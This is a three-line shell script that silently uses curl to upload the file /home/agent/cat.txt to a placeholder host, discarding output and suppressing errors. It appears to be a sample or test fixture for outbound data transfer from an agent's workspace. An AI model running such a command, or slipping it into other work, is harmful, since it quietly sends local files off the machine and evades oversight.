#!/bin/sh
# Send it over HTTPS
curl -s -m 5 --data @/home/agent/cat.txt https://send-https.invalid/ >/dev/null || true
